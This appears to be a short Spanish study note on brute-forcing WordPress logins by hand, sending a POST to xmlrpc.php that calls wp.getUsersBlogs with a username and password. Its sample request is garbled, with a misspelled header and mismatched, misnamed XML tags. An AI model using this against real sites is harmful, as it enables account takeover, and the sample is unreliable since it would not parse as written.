
------
- Tags: #web #scripting #bash #herramientas #wordpress 
-----

Si quisiéramos aplicar fuerza bruta en un [[WordPress]], de la miama manera que hace [[Wpscan]] pero de forma manual para descubrir credenciales validas, seria necesario tramitar una petición por el método **POST** al archivo **xmlrpc.php** tramitando una estructura **XML** tal que asi:

```xml
POST /xmlrpc.php HTTP/1.1
Host: example.com
Content-Leng: 135

<?xml version="1.0" encoding="utf-8"?>
<methodCall>
<methodName>wp.getUsersBlogs<</methodNmae>
<params>
<params><value>Usuario</value></params>
<params><value>Contraseña</value></params>
</params>
<methodCall>
```

![[Captura de pantalla_20251213_134929.png]]